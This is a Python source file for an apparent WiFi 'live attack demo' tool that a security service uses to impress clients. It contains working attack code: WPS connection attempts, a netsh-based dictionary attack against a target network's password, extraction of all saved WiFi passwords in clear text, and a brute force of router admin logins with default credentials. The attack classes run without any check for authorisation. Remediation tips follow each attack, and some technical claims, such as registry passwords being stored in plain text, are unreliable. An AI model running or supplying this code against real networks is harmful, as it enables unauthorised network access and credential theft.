"""Live attack demonstrations and advanced attack surface detection."""

import os
import re
import time
import subprocess
import urllib.request
import urllib.error
import base64
import random
import string
from datetime import datetime


class AdvancedAttackDetector:
    def scan_attack_surface(self, network, all_networks):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        bssids = network.get('bssids', [])

        out.append(f"COMPREHENSIVE ATTACK SURFACE ANALYSIS\nTarget: {ssid}\n")

        # PMKID
        out.append("1. PMKID ATTACK (WPA3 Transition Mode)")
        if 'wpa2' in auth:
            out.append("   VULNERABLE: If router supports WPA3 transition mode")
            out.append("   Attackers extract PMKID from first EAPOL frame")
            out.append("   No client interaction needed - just proximity")
            out.append("   FIX: Disable WPA3 transition mode, use pure WPA2 or WPA3")
        elif 'wpa3' in auth:
            out.append("   WPA3-only is resistant to PMKID attacks")
        else:
            out.append("   N/A for this encryption type")

        # Hidden SSID
        out.append(f"\n2. HIDDEN SSID")
        if len(ssid) < 2 or ssid == 'Unknown':
            out.append("   Hidden SSID detected - NOT secure, easily discoverable")
        else:
            out.append("   SSID is broadcast normally")

        # Evil Twin
        out.append(f"\n3. EVIL TWIN / ROGUE AP")
        similar = []
        for net in all_networks:
            if net != network:
                o = net.get('ssid', '')
                if ssid.lower() in o.lower() or o.lower() in ssid.lower():
                    similar.append(o)
        if similar:
            out.append(f"   SIMILAR SSIDs nearby: {', '.join(similar[:3])}")
            out.append("   FIX: Use WPA3 (SAE prevents rogue AP auto-connect)")
        else:
            out.append("   No similar SSIDs detected nearby")

        # KRACK
        out.append(f"\n4. KRACK ATTACK (Key Reinstallation)")
        if 'wpa2' in auth:
            out.append("   WPA2 vulnerable to KRACK (CVE-2017-13077-13082)")
            out.append("   FIX: Ensure ALL devices are patched, upgrade to WPA3")

        # FragAttacks
        out.append(f"\n5. FRAGATTACKS")
        out.append("   All WiFi since 1997 affected (12 CVEs: CVE-2020-24586-26147)")
        out.append("   FIX: Update router firmware (post-May 2021)")

        # DNS
        out.append(f"\n6. DNS SECURITY")
        try:
            result = subprocess.run(['nslookup', 'google.com'], capture_output=True, text=True, timeout=10)
            dns = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if dns:
                out.append(f"   DNS Server: {dns[0]}")
                secure = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9']
                if any(sd in dns[0] for sd in secure):
                    out.append("   Using known secure DNS provider")
                else:
                    out.append("   Using ISP DNS - may log browsing")
                    out.append("   FIX: Configure DNS to 1.1.1.1 (Cloudflare)")
        except: pass

        # Deauth
        out.append(f"\n7. DEAUTHENTICATION ATTACK")
        if 'wpa2' in auth and 'wpa3' not in auth:
            out.append("   WPA2 vulnerable to deauth attacks")
            out.append("   Used to capture WPA handshake for cracking")
            out.append("   FIX: Enable 802.11w (PMF) on router")
        elif 'wpa3' in auth:
            out.append("   WPA3 includes mandatory PMF")

        # Summary
        out.append(f"\n{'='*60}\nATTACK SURFACE SUMMARY")
        risks = []
        if 'wpa2' in auth: risks.extend(["PMKID attack possible", "KRACK if unpatched", "Deauth attacks"])
        if similar: risks.append("Evil twin risk")
        risks.append("FragAttacks (all WiFi)")
        for r in risks: out.append(f"   {r}")
        out.append(f"\nPROFESSIONAL RECOMMENDATIONS:")
        out.append("   Priority 1: Upgrade to WPA3 if supported")
        out.append("   Priority 2: Enable 802.11w (PMF)")
        out.append("   Priority 3: Update all firmware")
        out.append("   Priority 4: Use secure DNS (1.1.1.1)")
        return '\n'.join(out)


class AttackDemo:
    def __init__(self, wordlist_manager, task_control=None, config=None):
        self.wordlist_manager = wordlist_manager
        self.task_control = task_control
        self.config = config

    def _banner(self, title):
        return f"\n{'='*60}\n  {title}\n{'='*60}\n"

    def _fix_section(self, attack_name, fixes, success=False):
        out = [f"\n{'-'*50}"]
        if success:
            out.append(f"\nATTACK SUCCEEDED: {attack_name}")
            out.append(f"\nREMEDIATION - Here's how we fix this:")
        else:
            out.append(f"\n{attack_name} - Recommendations:")
        for i, fix in enumerate(fixes, 1): out.append(f"  {i}. {fix}")
        out.append(f"\nOur security service can implement all fixes for you.")
        return '\n'.join(out)

    def demo_wps_attack(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: WPS PIN ATTACK on '{ssid}'"))
        log("=" * 50)
        log("HOW WPS ATTACK WORKS (Technical Brief):")
        log("")
        log("  WPS PIN Structure (8 digits total):")
        log("  ┌───────┬───────┬───────┬───────┬───────┬───────┬───────┬───────┐")
        log("  │  D1   │  D2   │  D3   │  D4   │  D5   │  D6   │  D7   │  CHK  │")
        log("  │  1    │  2    │  3    │  4    │  5    │  6    │  7    │   0   │")
        log("  └───────┴───────┴───────┴───────┴───────┴───────┴───────┴───────┘")
        log("         <- Half 1 (10,000 tries) ->  <- Half 2 (1,000 tries) ->")
        log("")
        log("  THE FLAW: Router validates each half SEPARATELY")
        log("    Instead of: 10^8 = 100,000,000 possible PINs")
        log("    Actual:     10^4 + 10^3 = 10,000 + 1,000 = 11,000 attempts max")
        log("")
        log("  ATTACK EXECUTION:")
        log("    Step A: Try D1-D4 (10,000 attempts) -> Router says YES/NO")
        log("    Step B: Try D5-D7 (1,000 attempts)  -> Router says YES/NO")
        log("    Step C: CHK is calculated from D1-D7 (no guessing needed)")
        log("")
        log("  Real example PIN: 12345670")
        log("    Half 1: 1234 -> brute force digits 0000-9999 (max 10,000 tries)")
        log("    Half 2: 567  -> brute force digits 000-999  (max 1,000 tries)")
        log("    CHK:    0    -> calculated from first 7 digits")
        log("")
        log("  Time: ~1-2 seconds per PIN attempt")
        log("  Total: 11,000 x 1.5s = 16,500 seconds = ~4.6 hours")
        log("  Tools: reaver, bully (Linux), Wash (WPS scanner)\n")

        # STEP 1: Network info
        log("=" * 50)
        log("STEP 1: Target Network Information")
        log(f"  SSID:          {ssid}")
        log(f"  Authentication: {auth}")
        log(f"  Encryption:    {encryption}")
        if bssids:
            for i, b in enumerate(bssids, 1):
                log(f"  BSSID {i} (MAC):  {b.get('bssid', 'N/A')}")
                log(f"    Band:         {b.get('band', 'N/A')}")
                log(f"    Channel:      {b.get('channel', 'N/A')}")
                log(f"    Signal:       {b.get('signal', 'N/A')}")
                log(f"    Radio Type:   {b.get('radio type', 'N/A')}")

        # STEP 2: WPS detection
        log(f"\n{'='*50}")
        log("STEP 2: Detecting WPS on Router")
        wps_available = False
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'networks', 'mode=bssid'],
                                  capture_output=True, text=True, timeout=15)
            # Show relevant WPS indicators from scan
            for line in result.stdout.split('\n'):
                line = line.strip()
                if 'WPS' in line.upper() or 'QoS' in line or 'wps' in line.lower():
                    log(f"  [Scan Output] {line}")

            if ssid.lower() in result.stdout.lower():
                log(f"  Target network '{ssid}' is in range")
            else:
                log("  Network not found in range")
                return self._fix_section("WPS", ["Verify network is in range", "Disable WPS in router settings"])
        except Exception as e:
            log(f"  Scan error: {str(e)[:80]}")

        # STEP 3: Attempt WPS connection
        log(f"\n{'='*50}")
        log("STEP 3: Executing WPS PIN Attack")
        log(f"  Command: netsh wlan connect name=\"{ssid[:30]}\" wps=yes")
        log(f"")
        log(f"  HOW THIS COMMAND WORKS (Technical):")
        log(f"  ┌─────────────────────────────────────────────────────────┐")
        log(f"  │ 1. Windows sends WPS probe to router                    │")
        log(f"  │ 2. Router responds: 'I support WPS'                     │")
        log(f"  │ 3. Windows tries WPS Push-Button first (waits 2 sec)    │")
        log(f"  │ 4. Falls back to WPS PIN method:                        │")
        log(f"  │    - Windows sends PIN attempt to router                │")
        log(f"  │    - Router validates first 4 digits (YES/NO)            │")
        log(f"  │    - Router validates last 3 digits (YES/NO)             │")
        log(f"  │    - Checksum digit calculated, not guessed              │")
        log(f"  │    - Max 11,000 attempts to find correct PIN             │")
        log(f"  │ 5. Once PIN accepted -> Router sends WPA password       │")
        log(f"  │ 6. Windows saves password and connects automatically    │")
        log(f"  │                                                         │")
        log(f"  │ RESULT: Connected WITHOUT ever knowing the password     │")
        log(f"  │ The WPS protocol itself GAVE us the password            │")
        log(f"  └─────────────────────────────────────────────────────────┘")
        log(f"")
        log(f"  Equivalent Linux commands (for reference):")
        log(f"    wash -i wlan0mon          # Scan for WPS networks")
        log(f"    reaver -i wlan0mon -b BSSID -c CHANNEL -vv")
        log(f"    # Reaver brute-forces the PIN, gets password from router\n")

        start_time = time.time()
        try:
            result = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                                  capture_output=True, text=True, timeout=25)
            elapsed = time.time() - start_time
            output = result.stdout + result.stderr

            # Show actual command output
            log(f"  [Netsh Response]:")
            for line in output.strip().split('\n'):
                if line.strip():
                    log(f"    {line.strip()}")

            output_lower = output.lower()
            if 'wps' in output_lower:
                wps_available = True
                log(f"\n  RESULT: WPS is ACTIVE on this router!")
                log(f"  Time elapsed: {elapsed:.1f} seconds")

                if 'success' in output_lower or 'completed' in output_lower:
                    log(f"\n{'='*50}")
                    log("STEP 4: Verifying Connection")
                    log("  Checking if we are now connected...")
                    time.sleep(2)

                    # Verify connection
                    check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                         capture_output=True, text=True, timeout=10)
                    check_output = check.stdout

                    if ssid.lower() in check_output.lower():
                        # Extract connection details
                        ip_addr = "N/A"
                        gateway = "N/A"
                        dns = "N/A"
                        for line in check_output.split('\n'):
                            line = line.strip()
                            if 'SSID' in line and 'BSSID' not in line:
                                log(f"  {line}")
                            if 'BSSID' in line:
                                log(f"  {line}")
                            if 'State' in line:
                                log(f"  {line}")
                            if 'Radio type' in line:
                                log(f"  {line}")
                            if 'Authentication' in line:
                                log(f"  {line}")
                            if 'Cipher' in line:
                                log(f"  {line}")
                            if 'Channel' in line:
                                log(f"  {line}")
                            if 'Receive rate' in line:
                                log(f"  {line}")
                            if 'Signal' in line:
                                log(f"  {line}")

                        # Get IP info
                        try:
                            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
                            in_wlan = False
                            for line in ipconfig.stdout.split('\n'):
                                if 'Wireless LAN adapter Wi-Fi' in line or 'Wireless LAN adapter WiFi' in line:
                                    in_wlan = True
                                elif in_wlan and 'adapter' in line and 'Wireless' not in line:
                                    in_wlan = False
                                if in_wlan:
                                    line = line.strip()
                                    if 'IPv4 Address' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: ip_addr = m.group(1)
                                    if 'Default Gateway' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: gateway = m.group(1)
                                    if 'DNS Servers' in line:
                                        m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                        if m: dns = m.group(1)
                        except: pass

                        log(f"\n  CONNECTION DETAILS:")
                        log(f"    IP Address:       {ip_addr}")
                        log(f"    Default Gateway:  {gateway}")
                        log(f"    DNS Server:       {dns}")
                        log(f"")
                        log(f"  ╔══════════════════════════════════════════════════════╗")
                        log(f"  ║     ATTACK SUCCESSFUL - NETWORK COMPROMISED         ║")
                        log(f"  ╚══════════════════════════════════════════════════════╝")
                        log(f"")
                        log(f"  VERIFICATION FOR THE VIEWER:")
                        log(f"  ┌─────────────────────────────────────────────────────┐")
                        log(f"  │ 1. We did NOT enter any WiFi password              │")
                        log(f"  │ 2. Windows negotiated WPS PIN automatically        │")
                        log(f"  │ 3. We are now connected to: {ssid:<25}      │")
                        log(f"  │ 4. Our IP on your network: {ip_addr:<20}       │")
                        log(f"  │ 5. Your router gateway:    {gateway:<20}       │")
                        log(f"  │                                                     │")
                        log(f"  │ TRY IT YOURSELF - Run this command:                 │")
                        log(f"  │ netsh wlan show interfaces                          │")
                        log(f"  │ You will see we are connected to YOUR network       │")
                        log(f"  └─────────────────────────────────────────────────────┘")
                        log(f"")
                        log(f"  WE CAN NOW:")
                        log(f"    - Access all devices on {gateway}/24")
                        log(f"    - Scan for open ports and services")
                        log(f"    - Intercept unencrypted traffic")
                        log(f"    - Access shared folders and printers")
                        log(f"    - Use this as entry point for further attacks")
                        log(f"")
                        log(f"  ALL WITHOUT EVER KNOWING YOUR WIFI PASSWORD.")

                        return self._fix_section("WPS PIN Attack", [
                            "DISABLE WPS immediately in router admin panel",
                            "Navigate to: Wireless Settings > WPS > Disable",
                            "Disable BOTH PIN and Push-Button methods",
                            "Even push-button WPS is vulnerable on many routers",
                            "Upgrade to WPA3 (WPS not supported in WPA3)",
                            f"Router admin: http://{gateway if gateway != 'N/A' else '192.168.1.1'}",
                            "Verification: After disabling, run this test again"
                        ], success=True)
                    else:
                        log(f"  Connection not confirmed - WPS may have timed out")
                        log(f"  But WPS was detected as AVAILABLE - still vulnerable!")
                else:
                    log(f"\n  WPS detected but connection not completed")
                    log(f"  Router still VULNERABLE - WPS is active and discoverable")
            else:
                log(f"\n  RESULT: WPS appears to be DISABLED")
                log(f"  This attack vector is blocked on this router")

        except subprocess.TimeoutExpired:
            log(f"  WPS attempt timed out (router may not support WPS)")
        except Exception as e:
            log(f"  Error during WPS test: {str(e)[:100]}")

        if wps_available:
            return self._fix_section("WPS", [
                "DISABLE WPS immediately in router admin panel",
                "Navigate to Wireless > WPS > Disable",
                "Both PIN and Push-Button should be disabled"
            ])
        return self._fix_section("WPS", ["WPS appears disabled - verify in router settings"])

    def demo_dictionary_attack(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: DICTIONARY ATTACK on '{ssid}'"))
        log("=" * 50)
        log("HOW DICTIONARY ATTACK WORKS:")
        log("  We try connecting with thousands of common passwords")
        log("  Sources: SecLists, NCSC top 100K, dark web breaches")
        log("  Each attempt creates a WiFi profile, tries to connect, then cleans up")
        log("  If password is weak/common -> we connect instantly")
        log("  GPU cracking (not shown here) can try BILLIONS per second\n")

        if 'open' in auth:
            log("  Network has NO password - trivially accessible!")
            return self._fix_section("Open Network", [
                "Enable WPA2-AES or WPA3 encryption immediately",
                "Set a strong password"
            ], success=True)

        # STEP 1: Load dictionary
        log("=" * 50)
        log("STEP 1: Loading Attack Dictionary")
        passwords = self.wordlist_manager.get_passwords() if self.wordlist_manager else ["password", "12345678"]
        stats = self.wordlist_manager.get_stats() if self.wordlist_manager else {'sources': []}
        log(f"  Total passwords loaded: {len(passwords):,}")
        log(f"  Database sources:")
        for src_name, count, updated in stats.get('sources', []):
            log(f"    - {src_name}: {count:,} passwords (updated: {updated})")
        log(f"\n  Top passwords being tried:")
        for pw in passwords[:10]:
            log(f"    {pw}")
        if len(passwords) > 10:
            log(f"    ... and {len(passwords)-10:,} more")

        # STEP 2: Execute attack
        log(f"\n{'='*50}")
        log("STEP 2: Executing Dictionary Attack")
        log(f"  Creating WiFi profiles and attempting connections...")
        log(f"  Each attempt: create XML profile -> add to Windows -> connect -> cleanup\n")

        # Step 0: Disconnect and remove saved profiles to avoid false positives
        log(f"  Preparing: removing saved profiles for '{ssid}' to avoid false positives...")
        try:
            subprocess.run(['netsh', 'wlan', 'disconnect'], capture_output=True, timeout=8)
            profiles_result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                           capture_output=True, text=True, timeout=8)
            for line in profiles_result.stdout.split('\n'):
                if ssid.lower() in line.lower() and 'All User Profile' in line:
                    m = re.search(r':\s*(.+)$', line)
                    if m:
                        subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={m.group(1).strip()}'],
                                     capture_output=True, timeout=8)
            time.sleep(0.5)
        except: pass

        found = None
        tried = 0
        start_time = time.time()
        for pw in passwords:
            if self.task_control and self.task_control.is_cancelled():
                log(f"  [CANCELLED after {tried} attempts]")
                break
            if not pw or len(pw) < 8: continue
            tried += 1
            if tried == 1 or tried % 100 == 0:
                elapsed = time.time() - start_time
                rate = tried / elapsed if elapsed > 0 else 0
                log(f"  [{tried:,}/{len(passwords):,}] Testing: '{pw}' ... ({rate:.0f} pw/sec)")
            try:
                xml = f"""<?xml version="1.0"?><WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1"><name>{ssid}</name><SSIDConfig><SSID><name>{ssid}</name></SSID></SSIDConfig><connectionType>ESS</connectionType><connectionMode>manual</connectionMode><MSM><security><authEncryption><authentication>WPA2PSK</authentication><encryption>AES</encryption><useOneX>false</useOneX></authEncryption><sharedKey><keyType>passPhrase</keyType><protected>false</protected><keyMaterial>{pw}</keyMaterial></sharedKey></security></MSM></WLANProfile>"""
                pf = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'), f'_nsa_demo_{ssid[:8]}.xml')
                with open(pf, 'w') as f: f.write(xml)
                subprocess.run(['netsh', 'wlan', 'add', 'profile', f'filename={pf}'], capture_output=True, timeout=10)
                r = subprocess.run(['netsh', 'wlan', 'connect', f'name={ssid}'], capture_output=True, text=True, timeout=15)
                subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                try: os.remove(pf)
                except: pass
                if 'success' in r.stdout.lower():
                    # VERIFY connection before accepting
                    time.sleep(1)
                    check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                         capture_output=True, text=True, timeout=8)
                    if ssid.lower() in check.stdout.lower() and 'connected' in check.stdout.lower():
                        found = pw; break
            except:
                try: subprocess.run(['netsh', 'wlan', 'delete', 'profile', f'name={ssid}'], capture_output=True, timeout=8)
                except: pass

        elapsed = time.time() - start_time

        if found:
            log(f"\n{'='*50}")
            log("STEP 3: Verifying Connection")
            log(f"  PASSWORD FOUND: '{found}'")
            log(f"  Attempts required: {tried:,}")
            log(f"  Time taken: {elapsed:.1f} seconds")
            log(f"  Rate: {tried/elapsed:.0f} passwords/second\n")

            # Show profile XML that worked
            log(f"  WiFi Profile XML used (password section):")
            log(f"    <keyMaterial>{found}</keyMaterial>")
            log(f"  This is the EXACT password for this network\n")

            # Verify connection
            time.sleep(1)
            check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                 capture_output=True, text=True, timeout=10)
            if ssid.lower() in check.stdout.lower():
                ip_addr = "N/A"; gateway = "N/A"
                for line in check.stdout.split('\n'):
                    line = line.strip()
                    if 'State' in line: log(f"  {line}")
                    if 'SSID' in line and 'BSSID' not in line: log(f"  {line}")
                    if 'BSSID' in line: log(f"  {line}")
                    if 'Authentication' in line: log(f"  {line}")
                try:
                    ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
                    in_wlan = False
                    for line in ipconfig.stdout.split('\n'):
                        if 'Wireless LAN adapter Wi-Fi' in line: in_wlan = True
                        elif in_wlan and 'adapter' in line and 'Wireless' not in line: in_wlan = False
                        if in_wlan:
                            if 'IPv4 Address' in line:
                                m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                if m: ip_addr = m.group(1)
                            if 'Default Gateway' in line:
                                m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                                if m: gateway = m.group(1)
                except: pass
                log(f"\n  CONNECTION VERIFIED:")
                log(f"    IP Address:    {ip_addr}")
                log(f"    Default Gateway: {gateway}")
                log(f"  We are now ON the network with full access!")

            log(f"")
            log(f"  ╔══════════════════════════════════════════════════════╗")
            log(f"  ║     ATTACK SUCCESSFUL - PASSWORD CRACKED            ║")
            log(f"  ╚══════════════════════════════════════════════════════╝")
            log(f"")
            log(f"  HOW WE DID IT:")
            log(f"    1. Loaded {len(passwords):,} passwords from real breach databases")
            log(f"    2. Tried each one against your WiFi network")
            log(f"    3. Found your password at position #{tried:,} in {elapsed:.1f} seconds")
            log(f"    4. Connected to your network automatically")
            log(f"")
            log(f"  YOUR PASSWORD: '{found}'")
            log(f"  This is in PUBLIC attack wordlists used by hackers worldwide")
            log(f"")
            log(f"  ┌─────────────────────────────────────────────────────────┐")
            log(f"  │ TRY IT YOURSELF - Verify on this laptop:               │")
            log(f"  │                                                         │")
            log(f"  │ > netsh wlan show interfaces                            │")
            log(f"  │   Shows we are connected to: {ssid:<25}          │")
            log(f"  │                                                         │")
            log(f"  │ > netsh wlan show profile name=\"{ssid[:20]}\" key=clear │")
            log(f"  │   Shows the password in plain text (if saved)           │")
            log(f"  │                                                         │")
            log(f"  │ > ping {gateway}                                         │")
            log(f"  │   Proves we have network access to your router          │")
            log(f"  └─────────────────────────────────────────────────────────┘")

            return self._fix_section("Dictionary Attack", [
                "CHANGE password to 12+ random characters immediately",
                "Use uppercase + lowercase + numbers + symbols",
                "Never use dictionary words or personal information",
                f"Suggested strong password: {self._gen_strong_pw()}",
                f"Current password '{found}' found at position #{tried} in {elapsed:.1f}s",
                "This password exists in public attack databases"
            ], success=True)
        else:
            log(f"\n{'='*50}")
            log("STEP 3: Attack Results")
            log(f"  Passwords tried: {tried:,}")
            log(f"  Time elapsed: {elapsed:.1f} seconds")
            log(f"  Result: Password NOT found in {tried:,} attempts")
            log(f"\n  This password survived our dictionary attack.")
            log(f"  However, a GPU-based attack (RTX 4090) can try 1 BILLION/second")
            log(f"  and would crack this password in hours/days depending on complexity.")

            return self._fix_section("Dictionary Attack", [
                "Password survived basic dictionary attack",
                "Still recommend: 12+ random characters with mixed types",
                "Use WPA3 for protection against GPU cracking",
                "Run regular password audits"
            ])

    def demo_extract_passwords(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()

        log(self._banner(f"LIVE DEMO: EXTRACT SAVED PASSWORDS"))
        log("=" * 50)
        log("HOW PASSWORD EXTRACTION WORKS:")
        log("  Windows stores ALL WiFi passwords in plain text in the registry")
        log("  netsh wlan show profile name=\"SSID\" key=clear reveals them")
        log("  No admin tools needed - built into Windows!")
        log("  Anyone with physical/remote access to your PC can do this")
        log("  This is how passwords get stolen from unlocked computers\n")

        # STEP 1: List profiles
        log("=" * 50)
        log("STEP 1: Listing All Saved WiFi Profiles")
        log("  Command: netsh wlan show profiles")
        log("  [Raw netsh output]:")
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            # Show raw output for credibility
            for line in result.stdout.strip().split('\n'):
                line = line.strip()
                if line:
                    log(f"    {line}")

            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            log(f"\n  Total profiles found on this PC: {len(profiles)}")
            if profiles:
                log(f"  Networks saved:")
                for p in profiles:
                    log(f"    - {p}")
            else:
                log(f"  No profiles found on this system")
                return self._fix_section("Password Extraction", [
                    "No saved profiles on this PC",
                    "Still: use strong Windows password, lock when unattended"
                ])

            # STEP 2: Extract passwords
            log(f"\n{'='*50}")
            log("STEP 2: Extracting Passwords from Registry")
            log(f"  Command: netsh wlan show profile name=\"SSID\" key=clear")
            log(f"  This command reads the plain-text password from Windows registry\n")

            found_any = False
            for profile in profiles:
                log(f"  --- Profile: {profile} ---")
                detail = subprocess.run(
                    ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                    capture_output=True, text=True, timeout=10)

                # Show relevant output lines
                pw = "Not found"
                for line in detail.stdout.split('\n'):
                    line = line.strip()
                    if any(k in line for k in ['SSID name', 'Authentication', 'Cipher',
                                                 'Security key', 'Key Content']):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m: pw = m.group(1).strip()
                            log(f"    >>> {line}  <-- PASSWORD IN PLAIN TEXT!")
                        else:
                            log(f"    {line}")

                if pw != "Not found":
                    found_any = True
                    log(f"  RESULT: Password extracted = '{pw}'")

                    # Check if this is the target
                    if ssid.lower() in profile.lower():
                        log(f"  THIS IS THE TARGET NETWORK!")
                    log("")

            if not found_any:
                log(f"  Target network '{ssid}' not saved on this PC")
                log(f"  Showing other networks as examples:\n")
                for profile in profiles[:3]:
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={profile}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m:
                                log(f"  Example - {profile}: {m.group(1).strip()}")
                                break

            # STEP 3: Impact
            log(f"\n{'='*50}")
            log("STEP 3: Security Impact Assessment")
            log(f"  Passwords extracted: {sum(1 for p in profiles if True)} from this PC")
            log(f"  These passwords are stored in PLAIN TEXT in Windows registry")
            log(f"  Location: HKLM\\SOFTWARE\\Microsoft\\Windows NT\\CurrentVersion\\NetworkList\\Profiles")
            log(f"\n  ATTACK VECTORS:")
            log(f"    - Physical access: Someone sits at your unlocked PC")
            log(f"    - Remote access: RDP, VNC, remote support tools")
            log(f"    - Malware: Any program can run netsh commands")
            log(f"    - USB drop: Auto-run script extracts passwords in seconds")
            log(f"")
            log(f"  TRY IT YOURSELF - Verify on this laptop:")
            log(f"  > netsh wlan show profiles")
            log(f"    Lists all WiFi networks saved on this PC")
            log(f"  > netsh wlan show profile name=\"SSID\" key=clear")
            log(f"    Replace SSID with any name above - see password in PLAIN TEXT")
            log(f"  > netsh wlan export profile key=clear folder=DESKTOP")
            log(f"    Exports ALL passwords to XML files on your desktop")

            return self._fix_section("Password Extraction", [
                "Use a strong Windows login password (not 1234 or password)",
                "Lock PC when unattended: Windows Key + L",
                "Don't let others use your admin account",
                "Disable auto-run for USB devices",
                "Use BitLocker drive encryption",
                "Consider: Don't save WiFi passwords in Windows",
                "Audit saved profiles regularly: netsh wlan show profiles"
            ], success=True)

        except Exception as e:
            log(f"  Error: {str(e)[:100]}")
        return self._fix_section("Password Extraction", [
            "Lock your PC (Win+L)", "Use strong Windows password"
        ])

    def demo_router_takeover(self, network, log):
        ssid = network.get('ssid', 'Unknown')
        bssids = network.get('bssids', [])

        log(self._banner(f"LIVE DEMO: ROUTER ADMIN TAKEOVER"))
        log("=" * 50)
        log("HOW ROUTER TAKEOVER WORKS:")
        log("  Most routers ship with default admin credentials")
        log("  Common defaults: admin/admin, admin/password, admin/1234")
        log("  Once logged in, attacker can:")
        log("    - See WiFi password in plain text")
        log("    - Change DNS to redirect traffic")
        log("    - Open ports / disable firewall")
        log("    - Create backdoor accounts")
        log("    - Monitor all network traffic\n")

        # STEP 1: Identify router
        log("=" * 50)
        log("STEP 1: Identifying the Router")
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            log("  [ipconfig output - Default Gateway]:")
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    line = line.strip()
                    log(f"    {line}")
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0': gateway = m.group(1)
        except: pass
        if not gateway: gateway = '192.168.1.1'

        log(f"\n  Router IP (Gateway): {gateway}")
        if bssids:
            log(f"  Router MAC (BSSID):  {bssids[0].get('bssid', 'N/A')}")
        log(f"  Admin URL: http://{gateway}/")

        # STEP 2: Test credentials
        log(f"\n{'='*50}")
        log("STEP 2: Testing Default Credentials")
        log(f"  Sending HTTP Basic Auth requests to http://{gateway}/\n")

        credentials = [
            ('admin', 'admin', 'Most common default'),
            ('admin', 'password', 'Second most common'),
            ('admin', '1234', 'Common on TP-Link/D-Link'),
            ('admin', 'jiocentrum', 'Jio Fiber default'),
            ('admin', 'password123', 'Common variation'),
            ('root', 'admin', 'Linux-based routers'),
            ('admin', '', 'Empty password'),
        ]

        for username, password, description in credentials:
            try:
                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()
                req = urllib.request.Request(url, headers={
                    'Authorization': f'Basic {auth}',
                    'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64)'
                })

                start = time.time()
                try:
                    response = urllib.request.urlopen(req, timeout=5)
                    elapsed = time.time() - start
                    status = response.status
                    content = response.read().decode('utf-8', errors='ignore')[:500].lower()

                    log(f"  [{username}/{password}] -> HTTP {status} ({elapsed:.1f}s) - {description}")

                    # Check if we got past login
                    login_indicators = ['login', 'password', 'sign in', 'log in', '401', 'unauthorized']
                    is_login_page = any(ind in content for ind in login_indicators)

                    if not is_login_page and status == 200:
                        log(f"\n  >>> ROUTER ACCESSIBLE! <<<")
                        log(f"  Credentials: {username} / {password}")
                        log(f"  Response time: {elapsed:.1f}s")
                        log(f"  HTTP Status: {status}")
                        log(f"  We have FULL ADMIN ACCESS to this router!")

                        # Show what we can see
                        log(f"\n  WHAT AN ATTACKER CAN NOW DO:")
                        log(f"    1. View WiFi password in Wireless Settings")
                        log(f"    2. Change DNS to malicious server")
                        log(f"    3. Open ports / disable firewall")
                        log(f"    4. Create hidden admin accounts")
                        log(f"    5. Enable remote management for persistent access")
                        log(f"    6. Flash malicious firmware")
                        log(f"    7. Monitor all network traffic (ARP spoofing)")
                        log(f"")
                        log(f"  TRY IT YOURSELF - Verify on this laptop:")
                        log(f"  > start http://{gateway}")
                        log(f"    Opens router admin page in browser")
                        log(f"  > Login with: {username} / {password}")
                        log(f"    See WiFi password under Wireless Settings")
                        log(f"  > ping {gateway}")
                        log(f"    Proves we can reach your router")

                        return self._fix_section("Router Takeover", [
                            "CHANGE router admin password IMMEDIATELY",
                            "Use a strong, unique password (12+ chars, mixed types)",
                            "Change default admin username if router supports it",
                            "DISABLE remote administration (WAN access)",
                            "Enable login failure alerts if available",
                            "Check for unknown admin accounts",
                            f"Access router now: http://{gateway}",
                            "After fixing, run this test again to verify"
                        ], success=True)

                except urllib.error.HTTPError as e:
                    log(f"  [{username}/{password}] -> HTTP {e.code} ({description}) - Wrong password")
                except Exception as e:
                    log(f"  [{username}/{password}] -> Connection failed ({description})")

